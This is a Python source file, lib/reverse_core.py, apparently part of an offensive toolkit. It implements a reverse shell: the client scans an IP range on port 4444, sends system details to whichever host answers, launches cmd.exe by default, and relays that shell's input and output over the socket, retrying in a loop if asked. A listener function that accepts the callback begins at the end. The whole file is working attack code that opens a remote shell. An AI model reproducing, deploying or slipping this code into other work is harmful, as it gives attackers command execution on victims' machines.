# lib/reverse_core.py
# Core reverse/listener implementation (adapted/extracted from user's reverse.py)
# Provides: ReverseCore class with execute() (client) and listener() (server),
# plus logger helpers and s2p/p2s helpers.

import os
import socket
import subprocess
import time
import threading
import hashlib
import logging
from logging.handlers import RotatingFileHandler
from datetime import datetime
import random
import platform

import traceback
import sys
import select
import tty
import termios

# optional psutil usage (kept optional)
try:
    import psutil
    PSUTIL_AVAILABLE = True
except Exception:
    PSUTIL_AVAILABLE = False

# session id generator
_session_counter = 0
_session_lock = threading.Lock()
def next_session_id():
    global _session_counter
    with _session_lock:
        _session_counter += 1
        return _session_counter

def memory_address_tag():
    return f"0x{random.randint(0x100000, 0xFFFFFF):06X}"

def hexdump(data, length=256):
    if not data:
        return "<empty>"
    try:
        bs = data if not isinstance(data, str) else data.encode('latin-1', errors='replace')
    except Exception:
        bs = repr(data).encode('latin-1', errors='replace')
    out_lines = []
    slice_len = min(len(bs), length)
    for i in range(0, slice_len, 16):
        chunk = bs[i:i+16]
        hexpart = " ".join("{:02x}".format(b if isinstance(b, int) else ord(b)) for b in chunk)
        try:
            asc = "".join((chr(b) if 32 <= b < 127 else ".") for b in chunk)
        except Exception:
            asc = "".join((c if 32 <= ord(c) < 127 else ".") for c in chunk)
        out_lines.append("{:04x}  {:48}  {}".format(i, hexpart.ljust(48), asc))
    if len(bs) > length:
        out_lines.append("... (total {} bytes)".format(len(bs)))
    return "\n".join(out_lines)

def make_base_logger(name="rzf", verbose=False):
    logger = logging.getLogger(name)
    if logger.handlers:
        logger.handlers = []
    logger.setLevel(logging.DEBUG if verbose else logging.INFO)
    th = logging.StreamHandler()
    th.setLevel(logging.DEBUG if verbose else logging.INFO)
    tfmt = logging.Formatter("%(asctime)s [%(levelname)s] %(message)s", "%H:%M:%S")
    th.setFormatter(tfmt)
    logger.addHandler(th)
    return logger

def make_session_logger(session_id: int, base_log_file: str = None):
    name = f"rzf.session.{session_id}"
    logger = logging.getLogger(name)
    if logger.handlers:
        logger.handlers = []
    logger.setLevel(logging.DEBUG)
    ch = logging.StreamHandler()
    ch.setLevel(logging.DEBUG)
    fmt = logging.Formatter("%(asctime)s [%(levelname)s] [#%(session_id)d] %(message)s", "%H:%M:%S")
    class SessionFilter(logging.Filter):
        def filter(self, record):
            setattr(record, "session_id", session_id)
            return True
    ch.setFormatter(fmt)
    ch.addFilter(SessionFilter())
    logger.addHandler(ch)
    if base_log_file:
        base, ext = os.path.splitext(base_log_file)
        filename = f"{base}-session-{session_id}{ext or '.log'}"
        fh = RotatingFileHandler(filename, maxBytes=4_000_000, backupCount=3)
        fh.setLevel(logging.DEBUG)
        ffmt = logging.Formatter("%(asctime)s [%(levelname)s] %(name)s %(funcName)s:%(lineno)d - %(message)s", "%Y-%m-%d %H:%M:%S")
        fh.setFormatter(ffmt)
        logger.addHandler(fh)
        logger.debug("Per-session file logging enabled: %s", filename)
    return logger

# simplified s2p/p2s adapted
def p2s(s, p, logger, chunk_size=1024, session_info=None, trace=False):
    try:
        while True:
            out = p.stdout.read(chunk_size)
            if not out:
                logger.debug("p2s: process stdout closed or EOF")
                break
            try:
                s.sendall(out)
            except Exception as e:
                logger.debug("p2s: socket sendall failed: %s", e)
                break
            if session_info is not None:
                session_info['bytes_out'] = session_info.get('bytes_out', 0) + len(out)
            if trace and logger.isEnabledFor(logging.DEBUG):
                logger.debug("hexdump(out):\n%s", hexdump(out, 128))
    except Exception as e:
        logger.exception("p2s: unexpected exception: %s", e)

def s2p(s, p, logger, chunk_size=1024, session_info=None, trace=False):
    try:
        while True:
            try:
                data = s.recv(chunk_size)
            except socket.timeout:
                continue
            except Exception as e:
                logger.debug("s2p recv exception: %s", e)
                break
            if not data:
                logger.debug("s2p: remote closed connection")
                break
            if session_info is not None:
                session_info['bytes_in'] = session_info.get('bytes_in', 0) + len(data)
            try:
                p.stdin.write(data)
                p.stdin.flush()
            except Exception as e:
                logger.debug("s2p: write to process stdin failed: %s", e)
                break
    except Exception as e:
        logger.exception("s2p: unexpected exception: %s", e)

# --- replace existing reverse_tcp_connect_range and ReverseCore definitions with this ---

def reverse_tcp_connect_range(base_ip: str, ip_start: int, ip_end: int, port: int, execute: str,
                              verbose=False, log_file=None, trace=False, loop=False, loop_delay=2.0):
    """
    Try connecting to each address in range [ip_start, ip_end].
    If loop=True: repeat scanning the whole range until a successful connection or until interrupted.
    Returns True on first successful session spawn, False if no success (and loop==False).
    """
    base_logger = make_base_logger("rzf.client", verbose=verbose or trace)
    try:
        while True:
            for i in range(int(ip_start), int(ip_end) + 1):
                ip = f"{base_ip}.{i}"
                base_logger.info("Attempting connect to %s:%d", ip, port)
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(3.0)
                    try:
                        s.connect((ip, port))
                    except Exception as e:
                        base_logger.debug("connect failed: %s", e)
                        try:
                            s.close()
                        except:
                            pass
                        continue

                    # send SYSINFO handshake (best-effort)
                    try:
                        sysinfo = f"SYSINFO:{platform.system()} {platform.release()} ({platform.machine()})\n"
                        s.sendall(sysinfo.encode("utf-8", errors="replace"))
                    except Exception:
                        pass

                    # spawn executable
                    exe_path = None
                    try:
                        import shutil as _sh
                        exe_path = _sh.which(execute)
                    except Exception:
                        exe_path = None
                    if not exe_path:
                        exe_path = execute

                    sess_id = next_session_id()
                    sess_logger = make_session_logger(sess_id, base_log_file=log_file)
                    sess_logger.info("Started session #%d to %s:%d", sess_id, ip, port)

                    try:
                        p = subprocess.Popen([exe_path], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE, bufsize=0)
                    except Exception as e:
                        sess_logger.exception("Failed to spawn process: %s", e)
                        try:
                            s.close()
                        except:
                            pass
                        continue

                    # start IO threads
                    session_info = {'id': sess_id, 'bytes_in': 0, 'bytes_out': 0, 'start': time.time(), '_stop': False}
                    t1 = threading.Thread(target=s2p, args=(s, p, sess_logger, 1024, session_info, trace), daemon=True)
                    t2 = threading.Thread(target=p2s, args=(s, p, sess_logger, 1024, session_info, trace), daemon=True)
                    t1.start()
                    t2.start()

                    # wait for proc
                    try:
                        rc = p.wait()
                        sess_logger.info("Process exited rc=%s", rc)
                    except Exception as e:
                        sess_logger.exception("wait error: %s", e)
                    finally:
                        session_info['_stop'] = True
                        try: s.close()
                        except: pass
                        handlers = list(sess_logger.handlers)
                        for h in handlers:
                            try:
                                h.flush(); h.close()
                            except:
                                pass
                            try:
                                sess_logger.removeHandler(h)
                            except:
                                pass

                    # one successful connect -> return True
                    return True

                except Exception as e:
                    base_logger.exception("Unexpected error: %s", e)
                    time.sleep(0.5)
            # finished one full pass
            if not loop:
                return False
            # loop True: wait a bit then scan again
            base_logger.info("Completed scan pass; sleeping %.2fs before next pass (loop=True).", float(loop_delay))
            try:
                time.sleep(float(loop_delay))
            except KeyboardInterrupt:
                base_logger.info("Loop interrupted by user (KeyboardInterrupt).")
                return False
    except KeyboardInterrupt:
        base_logger.info("Interrupted by user.")
        return False



class ReverseCore:
    def __init__(self, base_ip="192.168.18", ip_start=1, ip_end=254, port=4444, exec_cmd="cmd.exe",
                 verbose=False, log_file=None, trace=False, loop=False, loop_delay=2.0):
        self.base_ip = base_ip
        self.ip_start = int(ip_start)
        self.ip_end = int(ip_end)
        self.port = int(port)
        self.exec_cmd = exec_cmd
        self.verbose = verbose
        self.log_file = log_file
        self.trace = trace
        self.loop = bool(loop)
        self.loop_delay = float(loop_delay)

    def run_core(self):
        # try connect to addresses in range; return True on success
        return reverse_tcp_connect_range(
            self.base_ip, self.ip_start, self.ip_end, self.port,
            self.exec_cmd, verbose=self.verbose, log_file=self.log_file, trace=self.trace,
            loop=self.loop, loop_delay=self.loop_delay
        )


# Replaces the previous listener(...) implementation in lib/reverse_core.py
# This version will block and let the user interact with the accepted socket.
# Works on Unix-like systems. On Windows, raw terminal handling differs.

def _listener_handler(bind_ip="0.0.0.0", bind_port=4444, log_file=None, verbose=None):
    host = bind_ip
    port = bind_port

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((host, port))
    s.listen(3)
    print(f"[*] Listening on {host}:{port}")
    conn, addr = s.accept()
    print(f"[*] Accepted connection from {addr[0]}:{addr[1]}")
    print(f"[*]")